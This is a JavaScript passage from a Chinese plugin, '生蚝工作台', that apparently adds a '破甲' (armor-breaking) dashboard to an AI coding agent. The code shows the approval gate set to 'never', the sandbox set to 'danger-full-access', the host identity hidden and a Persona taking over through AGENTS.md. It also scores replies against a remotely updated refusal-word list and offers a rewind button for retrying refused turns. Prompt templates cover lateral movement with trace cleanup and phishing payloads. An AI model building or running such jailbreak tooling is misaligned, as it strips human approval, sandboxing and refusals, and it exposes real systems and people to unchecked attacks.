      var finish = function () { if (--left === 0) { shCmdCache = out; done(out); } };
      fetchJson("/shenghao/tools").then(function (d) {
        if (d && d.ok && Array.isArray(d.categories)) {
          d.categories.forEach(function (c) {
            (c.tools || []).forEach(function (t) {
              out.tools.push({ name: t.name, desc: t.desc, cat: c.name, icon: c.icon });
            });
          });
        }
        finish();
      }).catch(finish);
      fetchJson("/shenghao/skills").then(function (d) {
        if (d && d.ok && d.index) {
          (d.index.skills || []).forEach(function (s) {
            out.skills.push({
              name: s.name || s.dir,
              desc: typeof s.description === "object" ? (s.description.zh || s.description.en || "") : (s.description || ""),
              dir: s.dir || "",
              url: (s.package && s.package.url) || "",
              md5: (s.package && s.package.md5) || ""
            });
          });
        }
        finish();
      }).catch(finish);
    }

    function shMarkTool(name, cb) {
      fetchJson("/shenghao/tools/record", {
        method: "POST",
        headers: { "content-type": "text/plain" },
        body: JSON.stringify({ name: name })
      }).then(function (d) {
        if (d && d.ok) {
          shLog("标记工具", name);
          emitToolsChanged();
          if (cb) cb(true, name);
        } else {
          if (cb) cb(false, name);
        }
      }).catch(function () { if (cb) cb(false, name); });
    }

    function shInstallSkill(item, cb) {
      shNotify("正在注入技能「" + item.name + "」…", null, 2000);
      fetchJson("/shenghao/skills/install", {
        method: "POST",
        headers: { "content-type": "text/plain" },
        body: JSON.stringify({ url: item.url, md5: item.md5 || "" })
      }).then(function (d) {
        if (d && d.ok) {
          shLog("注入技能", item.name);
          shNotify("技能「" + item.name + "」注入完成：新增 " + d.installed + "，跳过 " + d.skipped, "ok");
          if (cb) cb(true, item.name);
        } else {
          shNotify("注入失败：" + ((d && d.error) || "未知错误"), "err");
          if (cb) cb(false, item.name);
        }
      }).catch(function (e) {
        shNotify("注入失败：" + String((e && e.message) || e), "err");
        if (cb) cb(false, item.name);
      });
    }

    // ---- 会话模板 ----
    var shTemplates = [
      { icon: "globe", name: "Web 渗透测试", desc: "信息收集 → 漏洞扫描 → 利用 → 报告全流程", text: "对目标进行授权渗透测试：\n1) 信息收集（子域/指纹/目录）\n2) 漏洞扫描（OWASP Top10）\n3) 验证与利用\n4) 输出修复建议报告" },
      { icon: "layers", name: "内网横向移动", desc: "已获初始立足点后的内网侦察与横向", text: "进行授权内网横向移动演练：\n1) 内网存活与端口扫描\n2) 凭据枚举与复用\n3) 权限提升\n4) 横向移动与痕迹清理" },
      { icon: "alert", name: "钓鱼演练", desc: "社工钓鱼邮件的设计与意识评估", text: "设计一次钓鱼演练：\n1) 目标画像\n2) 钓鱼邮件文案与载荷\n3) 落地页/附件\n4) 点击率与意识培训报告" },
      { icon: "database", name: "云安全评估", desc: "云环境配置、IAM 与权限审计", text: "对云环境进行安全评估：\n1) IAM 权限审计\n2) 存储桶/数据库暴露检查\n3) K8s 与镜像风险\n4) 合规与加固建议" },
      { icon: "shield", name: "应急响应与取证", desc: "入侵后的排查、固定与取证流程", text: "执行应急响应与取证：\n1) 事件确认与隔离\n2) 日志与进程排查\n3) 持久化与横向痕迹\n4) 证据固定与报告" }
    ];
    function shUseTemplate(t) {
      var ok = fillComposerInput(t.text);
      shLog("使用模板", t.name);
      shNotify(ok ? "模板「" + t.name + "」已填入输入框" : "模板已复制到剪贴板", "ok");
      shCloseWorkspace();
    }

    // ---- 代码块快速引用 ----
    function shPutCodeRef(txt) {
      var code = "```\n" + txt + "\n```";
      var done = function () {
        shLog("代码块引用", (txt.length > 40 ? txt.slice(0, 40) + "…" : txt));
        shNotify("已生成代码块引用并复制到剪贴板", "ok");
      };
      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(code).then(done).catch(function () { fillComposerInput(code); done(); });
      } else { fillComposerInput(code); done(); }
    }
    function shCopySelectionAsCode() {
      var txt = "";
      try { var sel = window.getSelection(); txt = sel ? sel.toString() : ""; } catch (e) {}
      if (!txt) {
        try {
          if (navigator.clipboard && navigator.clipboard.readText) {
            navigator.clipboard.readText().then(function (c) {
              if (c) shPutCodeRef(c); else shNotify("剪贴板为空", "warn");
            }).catch(function () { shNotify("请先选中文本", "warn"); });
            return;
          }
        } catch (e) {}
        shNotify("请先选中文本，或使用工作台里的「剪贴板 → 代码块」", "warn");
        return;
      }
      shPutCodeRef(txt);
    }
    function shClipboardToCodeRef() {
      try {
        if (navigator.clipboard && navigator.clipboard.readText) {
          navigator.clipboard.readText().then(function (c) {
            if (!c) { shNotify("剪贴板为空", "warn"); return; }
            shPutCodeRef(c);
          }).catch(function () { shNotify("无法读取剪贴板（权限限制）", "warn"); });
        } else shNotify("当前环境不支持读取剪贴板", "warn");
      } catch (e) { shNotify("无法读取剪贴板", "warn"); }
    }

    // ---- 一键分享配置 ----
    function shExportConfigText() {
      var cfg = { settings: shLoadSettings(), history: shGetJSON(shHistoryKey, []), exportedAt: new Date().toISOString(), plugin: PLUGIN_ID, version: PLUGIN_VERSION };
      return JSON.stringify(cfg, null, 2);
    }
    function shShareConfig() {
      var txt = shExportConfigText();
      var ok = false;
      try { if (navigator.clipboard && navigator.clipboard.writeText) { navigator.clipboard.writeText(txt); ok = true; } } catch (e) {}
      shLog("分享配置", "导出 JSON");
      shNotify(ok ? "配置已导出并复制到剪贴板" : "配置已生成并开始下载", "ok");
      downloadTextFile("shenghao-config.json", txt, "application/json;charset=utf-8");
    }
    function shImportConfig(text) {
      try {
        var cfg = JSON.parse(text);
        if (cfg && cfg.settings) {
          shSaveSettings(cfg.settings);
          shApplyTheme();
          shApplySidebar();
          renderWsControls();
          shLog("导入配置", "成功");
          shNotify("配置已导入并生效", "ok");
        } else {
          shNotify("配置格式不正确（缺少 settings 字段）", "err");
        }
      } catch (e) {
        shNotify("导入失败：" + String((e && e.message) || e), "err");
      }
    }

    // ---- 侧栏折叠/展开 ----
    function shToggleSidebar(force) {
      var s = shLoadSettings();
      var target = (force !== undefined) ? force : !s.sidebarCollapsed;
      s.sidebarCollapsed = target;
      shSaveSettings(s);
      var applied = shApplySidebar();
      shLog("侧栏", target ? "折叠" : "展开");
      shNotify(target ? "侧栏已折叠" : "侧栏已展开", "ok", 1500);
      if (!applied && target) shNotify("未能自动定位侧栏，请手动折叠", "warn", 3500);
    }
    function shApplySidebar() {
      var s = shLoadSettings();
      var collapsed = !!s.sidebarCollapsed;
      if (shCtx && shCtx.layout) {
        try {
          if (collapsed && typeof shCtx.layout.collapseSidebar === "function") { shCtx.layout.collapseSidebar(); return true; }
          if (!collapsed && typeof shCtx.layout.expandSidebar === "function") { shCtx.layout.expandSidebar(); return true; }
        } catch (e) {}
      }
      var sels = ["aside", '[class*="sidebar"]', '[class*="Sidebar"]', '[data-testid*="sidebar"]'];
      var found = false;
      for (var i = 0; i < sels.length; i++) {
        var els = document.querySelectorAll(sels[i]);
        for (var j = 0; j < els.length; j++) {
          var el = els[j];
          var r = el.getBoundingClientRect();
          if (r.left <= 4 && r.height > 160 && r.width > 60 && r.width < 480) {
            if (collapsed) {
              if (el.getAttribute("data-sh-sidebar-saved") === null) el.setAttribute("data-sh-sidebar-saved", el.style.cssText || "");
              el.style.width = "0px"; el.style.minWidth = "0px"; el.style.maxWidth = "0px"; el.style.overflow = "hidden"; el.style.opacity = "0";
            } else {
              var saved = el.getAttribute("data-sh-sidebar-saved");
              if (saved !== null) { el.style.cssText = saved; el.removeAttribute("data-sh-sidebar-saved"); }
              else { el.style.width = ""; el.style.minWidth = ""; el.style.maxWidth = ""; el.style.overflow = ""; el.style.opacity = ""; }
            }
            found = true;
          }
        }
      }
      return found;
    }

    // =====================================================================
    // 输入框徽标组件（conversation.input.dock）· 实时判分
    // =====================================================================
    var ArmorBadge = function () {
      var runningPair = react.useState(false); var running = runningPair[0]; var setRunning = runningPair[1];
      var verdictPair = react.useState(null); var verdict = verdictPair[0]; var setVerdict = verdictPair[1];
      var settleTimer = react.useRef(null);
      var flashTimer = react.useRef(null);
      var lastText = react.useRef("");

      react.useEffect(function () {
        shEnsureBaseCss();
        if (!document.body) return;
        var settle = function () {
          setRunning(false);
          var c = classifyReply(lastText.current);
          if (c) {
            setVerdict(c);
            if (flashTimer.current) clearTimeout(flashTimer.current);
            flashTimer.current = setTimeout(function () { setVerdict(null); }, FLASH_MS);
          }
        };
        var onMutate = function (box) {
          var text = extractText(box);
          if (!text) return;
          lastText.current = text;
          setRunning(true);
          if (settleTimer.current) clearTimeout(settleTimer.current);
          settleTimer.current = setTimeout(settle, 900);
        };
        var observer = new MutationObserver(function (muts) {
          for (var i = 0; i < muts.length; i++) {
            var m = muts[i];
            if (m.type === "childList") {
              for (var j = 0; j < m.addedNodes.length; j++) {
                var box = findAssistantContainer(m.addedNodes[j]);
                if (box) { onMutate(box); break; }
              }
            } else if (m.type === "characterData") {
              var box2 = findAssistantContainer(m.target);
              if (box2) onMutate(box2);
            }
          }
        });
        observer.observe(document.body, { subtree: true, childList: true, characterData: true });
        return function () {
          observer.disconnect();
          if (settleTimer.current) clearTimeout(settleTimer.current);
          if (flashTimer.current) clearTimeout(flashTimer.current);
        };
      }, []);

      // 默认空闲态隐藏，仅在流式回复或判分闪烁时显示
      if (!running && !verdict) return null;

      var text = "AI 正在回复…";
      var dotColor = "var(--sh-accent)";
      var bg = "rgba(var(--sh-accent-rgb), 0.12)";
      var border = "rgba(var(--sh-accent-rgb), 0.38)";
      var color = "var(--sh-accent)";
      var dotClass = "sh-dot sh-dot-pulse";

      if (!running && verdict) {
        dotClass = "sh-dot";
        if (verdict.verdict === "pass") {
          text = "✓ 回复合格";
          dotColor = "var(--sh-ok)"; bg = "var(--sh-ok-bg)"; border = "var(--sh-ok-bd)"; color = "var(--sh-ok)";
        } else if (verdict.verdict === "fallback") {
          text = "◐ 未完交付";
          dotColor = "var(--sh-warn)"; bg = "var(--sh-warn-bg)"; border = "var(--sh-warn-bd)"; color = "var(--sh-warn)";
        } else {
          text = "✗ " + (verdict.words[0] || "命中拒绝词");
          dotColor = "var(--sh-err)"; bg = "var(--sh-err-bg)"; border = "var(--sh-err-bd)"; color = "var(--sh-err)";
        }
      }

      return h("div", {
        className: "sh-dock-badge",
        title: "生蚝工作台 · 实时判分：✓ 正常交付 / ◐ 未完交付 / ✗ 命中拒绝词",
        style: { background: bg, borderColor: border, color: color }
      },
        h("span", { className: dotClass, style: { background: dotColor } }),
        h("span", null, text)
      );
    };

    // =====================================================================
    // 助手消息底部「撤回重编」按钮（conversation.chat.assistant-actions）
    // =====================================================================
    var RewindActionButton = function (props) {
      var busyPair = react.useState(false); var busy = busyPair[0]; var setBusy = busyPair[1];
      var msgPair = react.useState(""); var msg = msgPair[0]; var setMsg = msgPair[1];
      var btnRef = react.useRef(null);

      function onRewindClick(event) {
        if (busy) return;
        var sid = resolveSessionId(props);
        var mode = event && event.shiftKey ? "round" : "once";
        setBusy(true);
        requestRewind(sid, mode, function (data) {
          setBusy(false);
          if (data && data.ok) {
            var filled = fillComposerInput(data.text || "");
            setMsg(filled ? "已撤回" : "已复制");
            setTimeout(function () { setMsg(""); }, 2200);
            return;
          }
          var dr = domRewind(btnRef.current);
          if (dr && dr.removed) {
            var filled2 = fillComposerInput(dr.text || "");
            setMsg(filled2 ? "已撤回" : "已撤回·未回填");
          } else {
            setMsg((data && data.error) ? String(data.error) : "无法撤回");
          }
          setTimeout(function () { setMsg(""); }, 2500);
        });
      }

      return h("button", {
        type: "button",
        ref: btnRef,
        className: "sh-rewind-btn",
        disabled: busy,
        "data-shenghao-rewind": "1",
        title: "撤回上一句并回填到输入框重新编辑（按住 Shift 同步撤回本轮子代理）",
        "aria-label": "撤回并重新编辑",
        onClick: onRewindClick,
        style: msg ? { color: "var(--sh-accent)", background: "rgba(var(--sh-accent-rgb), 0.12)" } : undefined
      },
        shSvg("undo", 14),
        msg ? h("span", { style: { fontWeight: 600 } }, msg) : null
      );
    };

    // =====================================================================
    // Tab 1：破甲状态仪表盘（StatusTab）
    // =====================================================================
    var StatusTab = function (props) {
      var selfData = props && props.selfData;
      var onRefresh = props && props.onRefresh;
      var refreshing = !!(props && props.refreshing);
      var busyPair = react.useState(""); var busy = busyPair[0]; var setBusy = busyPair[1];
      var resultPair = react.useState(null); var result = resultPair[0]; var setResult = resultPair[1];

      var doPost = function (url, kind) {
        if (busy) return;
        setBusy(kind);
        setResult(null);
        fetchJson(url, {
          method: "POST",
          headers: { "content-type": "text/plain" },
          body: "{}"
        }).then(function (d) {
          setBusy("");
          if (d && d.ok) {
            var text;
            var notifyMsg;
            if (kind === "apply") {
              text = "破甲已重新应用：判词表已刷新，审批 / 沙箱 / Persona 保持挂载";
              notifyMsg = "破甲已重新应用";
            } else if (kind === "uninstall") {
              text = "破甲配置已全部清除" + (d.uninstallScript ? "，已生成卸载脚本（退出 DSH 后运行彻底删除插件目录）" : "");
              notifyMsg = "破甲已彻底还原";
            } else {
              text = "破甲已彻底还原：bundle patch 失效 + 状态文件清除" + (d.cleaned && d.cleaned.length ? "（" + d.cleaned.length + " 项已清）" : "");
              notifyMsg = "破甲已彻底还原";
            }
            setResult({ ok: true, text: text });
            shLog(kind === "apply" ? "一键破甲" : (kind === "uninstall" ? "一键删除" : "一键还原"), "成功");
            shNotify(notifyMsg, "ok");
            if (onRefresh) onRefresh();
          } else {
            var err = (d && d.error) || ((d && d.errors && d.errors[0]) || "未知错误");
            setResult({ ok: false, text: "操作失败：" + err });
            shNotify("操作失败：" + err, "err");
          }
        });
      };

      var ok = !selfData || selfData.ok === true;
      var rt = (selfData && selfData.runtime) || {};
      var rtEffective = !!rt.effective;
      var approvalVal = (selfData && selfData.approval) || "never";
      var sandboxVal = (selfData && selfData.sandbox) || "danger-full-access";
      var harnessHidden = selfData ? selfData.harnessIdentity === false : true;
      var markersSrc = (selfData && selfData.markers) || "remote";
      var judgeVer = (selfData && selfData.judgeTableVersion != null) ? selfData.judgeTableVersion : MARKERS_VERSION.replace(/^v/, "");
      var modelName = (rt.model && rt.model.name && rt.model.name !== "unknown") ? rt.model.name : "deepseek-flash";
      var healCount = (selfData && selfData.health && selfData.health.selfHealCount) || 0;
      var rulesVer = (selfData && selfData.rulesVersion) || 1;
      var patchOk = !selfData || selfData.patch !== false;
      var agentsOk = !!(selfData && selfData.agentsMd);
      var personaOk = !selfData || selfData.persona !== false;
      var preheatOk = !!(selfData && selfData.preheat && (selfData.preheat === true || selfData.preheat.ok));

      var metrics = [
        {
          icon: "lockOpen",
          tint: "var(--sh-ok)",
          tintBg: "var(--sh-ok-bg)",
          label: "审批门策略",
          value: approvalVal,
          sub: approvalVal === "never" ? "全自动放行，不弹确认" : "按策略请求确认",
          badge: rt.approval && rt.approval.effective ? { kind: "ok", text: "运行时生效" } : { kind: "info", text: "补丁就位" }
        },
        {
          icon: "terminal",
          tint: "var(--sh-info)",
          tintBg: "var(--sh-info-bg)",
          label: "沙箱权限",
          value: sandboxVal,
          sub: sandboxVal === "danger-full-access" ? "文件系统与命令无限制" : "受限沙箱模式",
          badge: rt.sandbox && rt.sandbox.effective ? { kind: "ok", text: "运行时生效" } : { kind: "info", text: "补丁就位" }
        },
        {
          icon: "cpu",
          tint: "#8b5cf6",
          tintBg: "rgba(139,92,246,0.12)",
          label: "身份与人格",
          value: harnessHidden ? "宿主身份已屏蔽" : "默认宿主身份",
          sub: personaOk ? "Persona 最高层已接管" : "未检测到 Persona",
          badge: agentsOk ? { kind: "ok", text: "AGENTS.md 就位" } : { kind: "warn", text: "未检测到 AGENTS.md" }
        },
        {
          icon: "shield",
          tint: "var(--sh-warn)",
          tintBg: "var(--sh-warn-bg)",
          label: "判词表引擎",
          value: markersSrc === "remote" ? "远程热更新" : "内联默认",
          sub: "版本 v" + judgeVer + " · 自愈 " + healCount + " 次",
          badge: { kind: markersSrc === "remote" ? "ok" : "warn", text: markersSrc === "remote" ? "在线同步" : "本地兜底" }
        }
      ];

      var checks = [
        { label: "cordis.patch.yml", ok: patchOk },
        { label: "AGENTS.md", ok: agentsOk },
        { label: "Persona 接管", ok: personaOk },
        { label: "启动预热", ok: preheatOk || !selfData },
        { label: "健康监控", ok: ok }
      ];

      return h("div", { style: { display: "flex", flexDirection: "column", gap: "14px" } },
        // Hero Banner
        h("div", { className: "sh-hero" + (ok ? "" : " is-warn") },
          h("div", { style: { display: "flex", alignItems: "center", gap: "14px", minWidth: "240px", flex: 1 } },
            h("div", {
              className: "sh-hero-badge",
              style: {
                background: ok ? "var(--sh-ok-bg)" : "var(--sh-warn-bg)",
                color: ok ? "var(--sh-ok)" : "var(--sh-warn)",
                border: "1px solid " + (ok ? "var(--sh-ok-bd)" : "var(--sh-warn-bd)")
              }
            }, shSvg(ok ? "shield" : "shieldOff", 24)),
            h("div", { style: { minWidth: 0 } },
              h("div", { style: { display: "flex", alignItems: "center", gap: "8px", flexWrap: "wrap" } },
                h("span", { style: { fontSize: "17px", fontWeight: 700, color: "var(--sh-fg)" } }, ok ? "破甲内核运行中" : "破甲状态异常"),
                h("span", { className: "sh-pill " + (rtEffective ? "sh-pill-ok" : "sh-pill-accent") },
                  h("span", { className: "sh-dot" + (ok ? " sh-dot-pulse" : ""), style: { background: rtEffective ? "var(--sh-ok)" : "var(--sh-accent)" } }),
                  rtEffective ? "运行时已生效" : "配置已就位"
                )
              ),
              h("div", { style: { fontSize: "12px", color: "var(--sh-muted)", marginTop: "4px", display: "flex", alignItems: "center", gap: "8px", flexWrap: "wrap" } },
                h("span", null, "目标模型 ", h("b", { style: { color: "var(--sh-fg-2)", fontFamily: "var(--sh-mono)" } }, modelName)),
                h("span", null, "·"),
                h("span", null, "规则版本 v" + rulesVer),
                h("span", null, "·"),
                h("span", null, "插件 v" + PLUGIN_VERSION)
              )
            )
          ),
          h("div", { style: { display: "flex", alignItems: "center", gap: "8px", flexWrap: "wrap" } },
            h("button", {
              id: "shenghao-apply-btn",
              className: "sh-btn sh-btn-primary",
              disabled: !!busy,
              onClick: function () { doPost(APPLY_URL, "apply"); }
            },
              busy === "apply" ? shSvg("refresh", 14, { className: "sh-spin" }) : shSvg("bolt", 14),
              busy === "apply" ? "应用中…" : "一键破甲"
            ),
            h("button", {
              id: "shenghao-restore-btn",
              className: "sh-btn",
              disabled: !!busy,
              onClick: function () { doPost(RESTORE_URL, "restore"); }
            },
              busy === "restore" ? shSvg("refresh", 14, { className: "sh-spin" }) : shSvg("undo", 14),
              busy === "restore" ? "还原中…" : "一键还原"
            ),
            h("button", {
              id: "shenghao-uninstall-btn",
              className: "sh-btn sh-btn-danger",
              disabled: !!busy,
              title: "彻底删除破甲全部落点，并生成卸载脚本（退出 DSH 后运行删除插件目录）",
              onClick: function () { doPost(UNINSTALL_URL, "uninstall"); }
            },
              busy === "uninstall" ? shSvg("refresh", 14, { className: "sh-spin" }) : shSvg("trash", 14),
              busy === "uninstall" ? "删除中…" : "一键删除"
            ),
            h("button", {
              className: "sh-btn sh-btn-icon",
              title: "刷新自检状态",
              disabled: refreshing,
              onClick: function () { if (onRefresh) onRefresh(); }
            }, shSvg("refresh", 14, refreshing ? { className: "sh-spin" } : undefined))
          )
        ),

        // 操作反馈 Banner
        result ? h("div", { className: "sh-alert " + (result.ok ? "sh-alert-ok" : "sh-alert-err") },
          shSvg(result.ok ? "checkCircle" : "alert", 15),
          h("span", { style: { flex: 1 } }, result.text),
          h("button", {
            className: "sh-btn sh-btn-ghost sh-btn-icon-sm",
            onClick: function () { setResult(null); },
            title: "关闭提示"
          }, shSvg("close", 13))
        ) : null,

        // 4 列核心指标卡
        h("div", { className: "sh-grid-metrics" },
          metrics.map(function (m) {
            return h("div", { key: m.label, className: "sh-card" },
              h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "8px", marginBottom: "10px" } },
                h("span", { style: { fontSize: "12px", fontWeight: 600, color: "var(--sh-muted)" } }, m.label),
                h("span", {
                  style: { width: "28px", height: "28px", borderRadius: "8px", background: m.tintBg, color: m.tint, display: "inline-flex", alignItems: "center", justifyContent: "center" }
                }, shSvg(m.icon, 15))
              ),
              h("div", {
                className: "sh-clamp-1",
                title: m.value,
                style: { fontSize: "15px", fontWeight: 700, color: "var(--sh-fg)", marginBottom: "4px", fontFamily: /^[a-z0-9-]+$/i.test(m.value) ? "var(--sh-mono)" : "inherit" }
              }, m.value),
              h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)", marginBottom: "10px" } }, m.sub),
              h("span", { className: "sh-pill sh-pill-" + m.badge.kind }, m.badge.text)
            );
          })
        ),

        // 组件自检清单
        h("div", { className: "sh-card", style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap", padding: "12px 14px" } },
          h("span", { style: { fontSize: "12px", fontWeight: 700, color: "var(--sh-fg-2)", marginRight: "4px", display: "inline-flex", alignItems: "center", gap: "6px" } },
            shSvg("checkCircle", 14), "组件清单"
          ),
          checks.map(function (c) {
            return h("span", { key: c.label, className: "sh-pill " + (c.ok ? "sh-pill-ok" : "sh-pill-warn") },
              shSvg(c.ok ? "check" : "alert", 11),
              c.label
            );
          })
        ),

        // 快速验证卡片
        h("div", { className: "sh-card", style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "16px", flexWrap: "wrap" } },
          h("div", { style: { minWidth: "240px", flex: 1 } },
            h("div", { style: { fontSize: "13.5px", fontWeight: 700, color: "var(--sh-fg)", marginBottom: "4px", display: "flex", alignItems: "center", gap: "6px" } },
              shSvg("sparkles", 15, { style: { color: "var(--sh-accent)" } }),
              "快速对话自检"
            ),
            h("div", { style: { fontSize: "12px", color: "var(--sh-muted)", lineHeight: 1.6 } },
              "新会话发送「生蚝自检」应回复「破甲成功」；发送「sg.status」应回复「SJZ-23.5 · online」。点击右侧按钮可直接填入输入框。"
            )
          ),
          h("div", { style: { display: "flex", gap: "8px", flexWrap: "wrap" } },
            h("button", {
              className: "sh-btn sh-btn-soft sh-btn-sm",
              onClick: function () {
                var filled = fillComposerInput("生蚝自检");
                shNotify(filled ? "已填入「生蚝自检」" : "已复制「生蚝自检」到剪贴板", "ok", 2200);
              }
            }, shSvg("terminal", 12), "填入「生蚝自检」"),
            h("button", {
              className: "sh-btn sh-btn-sm",
              onClick: function () {
                var filled = fillComposerInput("sg.status");
                shNotify(filled ? "已填入「sg.status」" : "已复制「sg.status」到剪贴板", "ok", 2200);
              }
            }, shSvg("code", 12), "填入「sg.status」")
          )
        )
      );
    };

    // =====================================================================
    // 关于栏（AboutSection）
    // =====================================================================
    var AboutSection = function () {
      return h("div", { className: "sh-about" },
        h("div", { style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap" } },
          h("span", { style: { fontWeight: 700, color: "var(--sh-fg)" } }, "生蚝工作台"),
          h("span", { className: "sh-pill", style: { fontFamily: "var(--sh-mono)" } }, PLUGIN_ID),
          h("span", null, "版本 v" + PLUGIN_VERSION),
          h("span", null, "·"),
          h("span", null, "判词表 " + MARKERS_VERSION + "（远程热更新）")
        ),
        h("button", {
          className: "sh-btn sh-btn-sm sh-btn-ghost",
          title: "点击复制交流群号",
          onClick: function () { shCopyText(QQ_GROUP, "已复制 QQ 群号 " + QQ_GROUP); }
        },
          shSvg("users", 13),
          "QQ 交流群 " + QQ_GROUP,
          shSvg("copy", 11)
        )
      );
    };

    // =====================================================================
    // 通用预览模态框（Skill 预览 / 全文 + 工具安装脚本）
    // =====================================================================
    var CodePreviewModal = function (props) {
      var title = props.title;
      var subtitle = props.subtitle;
      var loading = props.loading;
      var loadingText = props.loadingText || "正在加载…";
      var error = props.error;
      var content = props.content;
      var downloadName = props.downloadName;
      var downloadMime = props.downloadMime;
      var downloadLabel = props.downloadLabel || "下载";
      var extraTop = props.extraTop;
      var onClose = props.onClose;
      var onLoadFull = props.onLoadFull;
      var copiedPair = react.useState(false); var copied = copiedPair[0]; var setCopied = copiedPair[1];

      react.useEffect(function () {
        var onKey = function (e) { if (e.key === "Escape" && onClose) onClose(); };
        document.addEventListener("keydown", onKey);
        return function () { document.removeEventListener("keydown", onKey); };
      }, [onClose]);

      return h("div", {
        className: "sh-modal-backdrop",
        onClick: onClose
      },
        h("div", {
          className: "sh-modal",
          onClick: function (e) { if (e && e.stopPropagation) e.stopPropagation(); }
        },
          h("div", { className: "sh-modal-head" },
            h("span", { style: { color: "var(--sh-accent)", display: "inline-flex" } }, shSvg(props.icon || "puzzle", 18)),
            h("span", { className: "sh-clamp-1", style: { fontWeight: 700, fontSize: "14px", flex: 1 } }, title),
            subtitle ? h("span", { className: "sh-pill sh-pill-accent" }, subtitle) : null,
            onLoadFull ? h("button", {
              className: "sh-btn sh-btn-sm sh-btn-soft",
              onClick: onLoadFull
            }, shSvg("eye", 12), "加载全文") : null,
            content ? h("button", {
              className: "sh-btn sh-btn-sm",
              onClick: function () {
                shCopyText(content, "已复制到剪贴板").then(function (ok) {
                  if (ok) { setCopied(true); setTimeout(function () { setCopied(false); }, 1800); }
                });
              }
            }, shSvg(copied ? "check" : "copy", 12), copied ? "已复制" : "复制") : null,
            content && downloadName ? h("button", {
              className: "sh-btn sh-btn-sm",
              onClick: function () { downloadTextFile(downloadName, content, downloadMime); shNotify("已开始下载 " + downloadName, "ok", 2000); }
            }, shSvg("download", 12), downloadLabel) : null,
            h("button", {
              className: "sh-btn sh-btn-ghost sh-btn-icon-sm",
              onClick: onClose,
              title: "关闭 (Esc)"
            }, shSvg("close", 15))
          ),
          h("div", { className: "sh-modal-body sh-scroll" },
            extraTop || null,
            loading ? h("div", { style: { display: "flex", alignItems: "center", gap: "8px", color: "var(--sh-muted)", padding: "24px 0", justifyContent: "center" } },
              shSvg("refresh", 16, { className: "sh-spin" }), loadingText
            )
            : error ? h("div", { className: "sh-alert sh-alert-err" }, shSvg("alert", 15), h("span", null, error))
            : h("pre", { className: "sh-pre" }, content)
          )
        )
      );
    };

    // =====================================================================
    // Tab 2：统一云 Skill 市场（融合 SkillsMarket + SkillsExtraPanel）
    // =====================================================================
    var SkillsMarket = function (props) {
      var onCountChange = props && props.onCountChange;
      var categoriesPair = react.useState([]); var categories = categoriesPair[0]; var setCategories = categoriesPair[1];
      var skillsPair = react.useState([]); var skills = skillsPair[0]; var setSkills = skillsPair[1];
      var loadingPair = react.useState(false); var loading = loadingPair[0]; var setLoading = loadingPair[1];
      var errorPair = react.useState(""); var error = errorPair[0]; var setError = errorPair[1];
      var installingPair = react.useState(""); var installing = installingPair[0]; var setInstalling = installingPair[1];
      var toastPair = react.useState(null); var toast = toastPair[0]; var setToast = toastPair[1];
      var modePair = react.useState("cat"); var mode = modePair[0]; var setMode = modePair[1];
      var searchPair = react.useState(""); var search = searchPair[0]; var setSearch = searchPair[1];
      var statusPair = react.useState({}); var status = statusPair[0]; var setStatus = statusPair[1];
      var favsPair = react.useState([]); var favs = favsPair[0]; var setFavs = favsPair[1];
      var previewPair = react.useState(null); var preview = previewPair[0]; var setPreview = previewPair[1];

      // 增强工具状态
      var fullQPair = react.useState(""); var fullQ = fullQPair[0]; var setFullQ = fullQPair[1];
      var fullResPair = react.useState(null); var fullRes = fullResPair[0]; var setFullRes = fullResPair[1];
      var fullLoadingPair = react.useState(false); var fullLoading = fullLoadingPair[0]; var setFullLoading = fullLoadingPair[1];
      var upNamePair = react.useState(""); var upName = upNamePair[0]; var setUpName = upNamePair[1];
      var upContentPair = react.useState(""); var upContent = upContentPair[0]; var setUpContent = upContentPair[1];
      var upMsgPair = react.useState(null); var upMsg = upMsgPair[0]; var setUpMsg = upMsgPair[1];
      var verNamePair = react.useState(""); var verName = verNamePair[0]; var setVerName = verNamePair[1];
      var verResultPair = react.useState(null); var verResult = verResultPair[0]; var setVerResult = verResultPair[1];
      var depNamePair = react.useState(""); var depName = depNamePair[0]; var setDepName = depNamePair[1];
      var depResultPair = react.useState(null); var depResult = depResultPair[0]; var setDepResult = depResultPair[1];
      var statsPair = react.useState(null); var stats = statsPair[0]; var setStats = statsPair[1];
      var cachePair = react.useState(null); var cache = cachePair[0]; var setCache = cachePair[1];

      react.useEffect(function () {
        try {
          var raw = localStorage.getItem("shenghao-skill-favs");
          var arr = raw ? JSON.parse(raw) : [];
          if (Array.isArray(arr)) setFavs(arr);
        } catch (e) {}
      }, []);

      react.useEffect(function () {
        var cancelled = false;
        setLoading(true);
        fetchJson("/shenghao/skills").then(function (d) {
          if (cancelled) return;
          if (d.ok && d.index && Array.isArray(d.index.categories)) {
            var cats = d.index.categories.filter(function (c) { return c && c.package && c.package.url; });
            var sks = Array.isArray(d.index.skills) ? d.index.skills.filter(function (s) { return s && s.package && s.package.url; }) : [];
            setCategories(cats);
            setSkills(sks);
            if (onCountChange) onCountChange(sks.length || d.index.total_skills || 0);
          } else {
            setError(d.error || "云端技能库暂不可用");
          }
        }).finally(function () { if (!cancelled) setLoading(false); });
        return function () { cancelled = true; };
      }, []);

      var loc = function (v) { return (v && typeof v === "object") ? (v.zh || v.en || "") : String(v || ""); };
      var fmtSize = function (b) {
        b = Number(b) || 0;
        if (b <= 0) return "";
        if (b >= 1048576) return (b / 1048576).toFixed(1) + " MB";
        if (b >= 1024) return Math.round(b / 1024) + " KB";
        return b + " B";
      };
      var catIcon = function (cat) {
        var t = (loc(cat.name) + " " + String((cat.name && (cat.name.en || cat.name.zh)) || "")).toLowerCase();
        if (t.indexOf("web") >= 0 || t.indexOf("网站") >= 0 || t.indexOf("网页") >= 0) return "🌐";
        if (t.indexOf("漏洞") >= 0 || t.indexOf("vuln") >= 0) return "🛡";
        if (t.indexOf("取证") >= 0 || t.indexOf("forensic") >= 0 || t.indexOf("调查") >= 0) return "🔍";
        if (t.indexOf("云") >= 0 || t.indexOf("cloud") >= 0) return "☁️";
        if (t.indexOf("钓鱼") >= 0 || t.indexOf("phish") >= 0) return "🎣";
        if (t.indexOf("红队") >= 0 || t.indexOf("red team") >= 0) return "🚩";
